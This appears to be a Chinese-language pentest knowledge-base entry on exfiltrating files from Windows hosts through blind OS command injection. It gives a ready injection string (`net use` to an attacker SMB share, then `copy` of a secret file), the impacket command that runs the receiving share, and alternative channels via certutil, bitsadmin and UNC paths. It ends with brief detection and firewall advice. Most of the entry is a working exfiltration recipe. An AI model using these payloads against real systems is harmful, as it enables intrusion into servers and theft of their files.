---
id: web-generic-command-injection-blind-exfil-smb-net-use-copy
title: 'Windows 盲命令注入用 SMB 共享外带：net use h: \\攻击者\web /user:... && copy 文件 h:\trophy.txt'
type: scenario
domain: web
path: web/generic
technique: blind-command-injection-smb-net-use-copy-exfil
tags:
- command-injection
- blind
- exfiltration
- smb
- windows
- net-use
- copy
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1340
  verified_at: '2026-12-17T01:26:50+08:00'
  notes: 'V1340 已对照原文全文与 17 张截图核对：net use h: \\192.168.107.135\web /user:auser qwerty && copy ... h:\trophy.txt 与图10 一致；修正 copy 源路径为截图中的 c:\secret\trophy.txt（原写 c:\a\secret\trophy.txt）；原文未给受影响版本。未实机复现。'
url: /docs/web/generic/web-generic-command-injection-blind-exfil-smb-net-use-copy/
draft: false
kb_aliases:
- SMB 共享外带
- net use copy 外带
- Windows 无回显 命令注入 外带
- net use 映射网络驱动器 复制文件
---

## 一句话结论

目标为 Windows 且盲命令注入无回显时，攻击者可在本机开一个带凭据的 SMB 共享，再注入 `net use h: \\attacker\web /user:{user} {password} && copy {file} h:\{filename}.txt`，靶机把文件复制进共享，攻击者在本地即可拿到文件。

## 原理

- Windows 原生命令 `net use` 可以把远程 SMB 共享映射成本地盘符（`h:`），并用 `/user:` 提供凭据完成认证；随后 `copy {file} h:\{filename}.txt` 把目标文件写进该共享。
- 数据方向是靶机主动出站连攻击者的 445 端口（SMB），因此不受“注入结果无回显”的限制，也不需要靶机有可被连入的端口。
- 用 `&&` 把两步串成一条注入命令（net use 成功后执行 copy）。

## 触发条件

- 目标为 Windows 系统，存在盲 OS 命令注入，可拼接多条命令（`&&`）。
- 靶机允许出站 SMB（TCP 445），能访问攻击者主机。
- 攻击者在本地/公网起可写的 SMB 共享并设置账号密码。

## 利用步骤

1. 攻击者起 SMB 共享，例如 Linux 上用 impacket `smbserver.py web . -username auser -password qwerty`，或 Windows 上新建共享目录并设账号。
2. 注入命令：`net use h: \\attacker\web /user:auser qwerty && copy c:\secret\trophy.txt h:\trophy.txt`。
3. 等待靶机完成连接与复制，在攻击者共享目录查看收到的文件。

## PoC

```text
注入命令（URL 编码前）：
127.0.0.1 & net use h: \\192.168.107.135\web /user:auser qwerty && copy c:\secret\trophy.txt h:\trophy.txt

攻击者侧共享：
impacket-smbserver web . -smb2support -username auser -password qwerty
# 或 Windows: 新建共享目录并授权账号
```

说明：仅用于授权测试；未对真实站点执行。

## 变体与关联

- 变体：不经 `net use`，直接 `copy {file} \\attacker\web\trophy.txt` 写 UNC 路径；`certutil -urlcache -f`、`bitsadmin /transfer` 走 HTTP；`move`/`xcopy` 同理。
- 关联：[[web-generic-command-injection-blind-exfil-netcat]]、[[web-generic-command-injection-blind-exfil-wget]]（Linux 侧常见外带通道）。
- 边界：需出站 445 放行；多数企业网络封禁出站 SMB 或仅允许域控，此时改走 HTTP/DNS。

## 检测与防御

- 检测：主机侧出现 `net use \\外部IP\... /user:` 与对陌生主机的 445 出站连接；`copy` 到 UNC 路径。
- 防御：防火墙默认封禁出站 SMB（445/139）；禁用不必要的 SMB 客户端；命令注入修复；限制 Web 进程权限。
